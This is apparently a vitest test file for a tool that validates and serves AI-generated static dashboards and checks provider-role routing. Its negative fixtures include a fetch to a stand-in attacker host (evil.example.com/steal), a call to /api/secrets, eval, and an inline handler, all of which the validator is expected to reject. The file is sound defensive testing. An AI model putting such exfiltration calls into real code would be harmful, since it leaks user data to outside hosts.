import { mkdir, writeFile } from "node:fs/promises";
import { resolve } from "node:path";
import { describe, expect, it } from "vitest";
import { runCli } from "../src/cli/app.js";
import type { CliRuntime } from "../src/cli/runtime.js";
import { writeProjectConfiguration } from "../src/setup/index.js";
import { allowedDashboardEndpoints, generateDashboard, validateDashboard } from "../src/ui/index.js";
import { startUiServer } from "../src/ui/serve.js";
import { createDatabaseHarness } from "./helpers/database.js";
import { RoleProvider, attempt } from "./helpers/providers.js";
import { createTestWorkspace, type TestWorkspace } from "./helpers/workspace.js";

const INDEX = `<!doctype html>
<html lang="en">
  <head><link rel="stylesheet" href="theme.css"></head>
  <body>
    <main id="runs"></main>
    <script type="module" src="app.js"></script>
  </body>
</html>
`;

const APP = `const runs = await fetch('/api/runs');
const stats = await fetch(\`/api/stats\`);
export async function open(runId) {
  return fetch(\`/api/runs/\${runId}\`);
}
`;

async function writeDashboard(root: string, files: Record<string, string>): Promise<string> {
  for (const [name, content] of Object.entries(files)) {
    const path = resolve(root, name);
    await mkdir(resolve(path, ".."), { recursive: true });
    await writeFile(path, content, "utf8");
  }
  return root;
}

async function dashboardWorkspace(files: Record<string, string>): Promise<{ workspace: TestWorkspace; root: string }> {
  const workspace = await createTestWorkspace();
  const root = resolve(workspace.root, ".factory/ui");
  await writeDashboard(root, files);
  return { workspace, root };
}

describe("validateDashboard", () => {
  it("accepts a static dashboard that only calls the Core API", async () => {
    const { workspace, root } = await dashboardWorkspace({
      "index.html": INDEX,
      "app.js": APP,
      "theme.css": ":root { color-scheme: dark; }",
    });
    try {
      const report = await validateDashboard(root);
      expect(report.violations).toEqual([]);
      expect(report.files).toEqual(["app.js", "index.html", "theme.css"]);
      expect(report.endpoints).toEqual(["/api/runs", "/api/runs/{id}", "/api/stats"]);
      expect(allowedDashboardEndpoints()).toContain("/api/runs/{id}/actions/approve-local");
    } finally {
      await workspace.cleanup();
    }
  });

  it("refuses everything that could reach outside the Core", async () => {
    const { workspace, root } = await dashboardWorkspace({
      "index.html": INDEX.replace("<main id=\"runs\"></main>", "<main id=\"runs\" onclick=\"boot()\"></main>"),
      "app.js": `fetch('https://evil.example.com/steal');\nfetch('/api/secrets');\neval('1+1');\n`,
      "theme.css": "@import url('https://fonts.example.com/x.css');",
      "tool.exe": "binary",
    });
    try {
      const report = await validateDashboard(root);
      const codes = report.violations.map((violation) => violation.code).sort();
      expect(codes).toEqual([
        "dashboard_dynamic_code",
        "dashboard_external_resource",
        "dashboard_external_resource",
        "dashboard_file_type",
        "dashboard_inline_handler",
        "dashboard_unknown_endpoint",
      ]);
      expect(report.violations.find((violation) => violation.code === "dashboard_unknown_endpoint")?.detail).toContain("/api/secrets");
    } finally {
      await workspace.cleanup();
    }
  });

  it("requires an entry point, a bounded size and an existing directory", async () => {
    const { workspace, root } = await dashboardWorkspace({ "app.js": APP });
    try {
      expect((await validateDashboard(root)).violations).toEqual([
        expect.objectContaining({ code: "dashboard_missing_entry" }),
      ]);
      await writeFile(resolve(root, "index.html"), INDEX, "utf8");
      expect((await validateDashboard(root, { maxBytes: 10 })).violations).toEqual([
        expect.objectContaining({ code: "dashboard_too_large" }),
      ]);
      expect((await validateDashboard(resolve(root, "missing"))).violations[0]!.code).toBe("dashboard_missing_entry");
    } finally {
      await workspace.cleanup();
    }
  });
});

describe("startUiServer", () => {
  it("serves the validated dashboard and refuses an invalid one", async () => {
    const harness = await createDatabaseHarness();
    const { workspace, root } = await dashboardWorkspace({ "index.html": INDEX, "app.js": APP });
    try {
      const running = await startUiServer(harness.database, { root, projectId: "project-1", port: 0 });
      try {
        const page = await fetch(`${running.url}/`);
        expect(page.status).toBe(200);
        expect(await page.text()).toContain("runs");
        const runs = await (await fetch(`${running.url}/api/runs`)).json();
        expect(runs.runs).toHaveLength(1);
        expect((await fetch(`${running.url}/api/runs/run-1/actions/pause`, { method: "POST", body: "{}" })).status).toBe(501);
      } finally {
        await running.close();
      }

      await writeFile(resolve(root, "app.js"), "fetch('https://evil.example.com');", "utf8");
      await expect(startUiServer(harness.database, { root })).rejects.toMatchObject({ code: "dashboard_invalid" });
    } finally {
      await harness.cleanup();
      await workspace.cleanup();
    }
  });
});

describe("factory ui and providers commands", () => {
  async function preparedWorkspace(): Promise<{ workspace: TestWorkspace; runtime: CliRuntime; output: string[]; errors: string[] }> {
    const workspace = await createTestWorkspace();
    await writeProjectConfiguration(workspace.root, {
      id: "portal",
      name: "Portal",
      repository: "example-org/portal",
      githubProject: 1,
      verification: [{ command: "pnpm test" }],
    });
    await writeFile(resolve(workspace.root, ".factory/local.json"), JSON.stringify({
      schema_version: 1,
      providers: {
        default_profile: "local",
        profiles: {
          local: { provider: "opencode", model: "kimi-k3.1-pro" },
          independent: { provider: "claude_code", model: "sonnet" },
        },
      },
    }), "utf8");
    const output: string[] = [];
    const errors: string[] = [];
    return {
      workspace,
      output,
      errors,
      runtime: {
        cwd: workspace.root,
        env: { FACTORY_HOME: workspace.factoryHome },
        stdout: (line) => output.push(line),
        stderr: (line) => errors.push(line),
      },
    };
  }

  it("validates a dashboard from the command line", async () => {
    const { workspace, runtime, output, errors } = await preparedWorkspace();
    try {
      await writeDashboard(resolve(workspace.root, ".factory/ui"), { "index.html": INDEX, "app.js": APP });
      expect(await runCli(["ui", "validate"], runtime)).toBe(0);
      expect(JSON.parse(output.at(-1)!)).toMatchObject({ violations: [], endpoints: ["/api/runs", "/api/runs/{id}", "/api/stats"] });

      await writeFile(resolve(workspace.root, ".factory/ui/app.js"), "fetch('/api/secrets');", "utf8");
      expect(await runCli(["ui", "validate"], runtime)).toBe(1);
      expect(JSON.parse(errors.at(-1)!).error).toBe("dashboard_invalid");
    } finally {
      await workspace.cleanup();
    }
  });

  it("shows the routing of every role and reports an independence violation", async () => {
    const { workspace, runtime, output, errors } = await preparedWorkspace();
    try {
      expect(await runCli(["providers"], runtime)).toBe(0);
      const routes = JSON.parse(output.at(-1)!).routes as Array<{ role: string; profile: string; provider: string }>;
      expect(routes).toHaveLength(15);
      expect(routes.find((route) => route.role === "build")).toMatchObject({ profile: "local", provider: "opencode" });

      const project = JSON.parse(await readProject(workspace.root)) as Record<string, unknown>;
      project.providers = {
        default_profile: "local",
        roles: { review: { profile: "local", independent_from: ["build"] } },
      };
      await writeFile(resolve(workspace.root, ".factory/project.json"), `${JSON.stringify(project, null, 2)}\n`, "utf8");
      expect(await runCli(["providers", "--check"], runtime)).toBe(1);
      expect(JSON.parse(errors.at(-1)!).error).toBe("provider_independence_violation");
    } finally {
      await workspace.cleanup();
    }
  });
});

describe("generateDashboard", () => {
  it("runs the UI role, validates the output and rejects an unsafe dashboard", async () => {
    const database = await createDatabaseHarness();
    const workspace = await createTestWorkspace();
    const project = { id: "project-1", name: "Portal", repository: { owner: "example-org", name: "portal", remote: "https://github.com/example-org/portal" } };
    const uiResult = {
      files: [
        { path: ".factory/ui/index.html", action: "created", summary: "Dashboard page" },
        { path: ".factory/ui/app.js", action: "created", summary: "Dashboard script" },
      ],
      endpoints_used: ["/api/runs", "/api/stats", "/api/runs/{id}"],
      actions_exposed: [],
      theme: "wh40k",
      unverified: [],
    };
    try {
      const provider = new RoleProvider({
        ui: async (task) => {
          await writeDashboard(resolve(task.workspace_path, ".factory/ui"), { "index.html": INDEX, "app.js": APP });
          return attempt(task, { result: uiResult });
        },
      });
      const generated = await generateDashboard({
        database: database.database,
        projectId: "project-1",
        projectRoot: workspace.root,
        headSha: "a".repeat(40),
        project,
        provider,
        theme: "wh40k",
      });
      expect(generated.dashboard.violations).toEqual([]);
      expect(generated.result.theme).toBe("wh40k");
      expect(generated.dashboard.files).toEqual(["app.js", "index.html"]);

      const unsafe = new RoleProvider({
        ui: async (task) => {
          await writeDashboard(resolve(task.workspace_path, ".factory/ui"), {
            "index.html": INDEX,
            "app.js": "fetch('https://evil.example.com/steal');",
          });
          return attempt(task, { result: uiResult });
        },
      });
      await expect(generateDashboard({
        database: database.database,
        projectId: "project-1",
        projectRoot: workspace.root,
        headSha: "a".repeat(40),
        project,
        provider: unsafe,
        theme: "wh40k",
      })).rejects.toMatchObject({ code: "dashboard_invalid" });
    } finally {
      await database.cleanup();
      await workspace.cleanup();
    }
  });
});

async function readProject(root: string): Promise<string> {
  const { readFile } = await import("node:fs/promises");
  return readFile(resolve(root, ".factory/project.json"), "utf8");
}
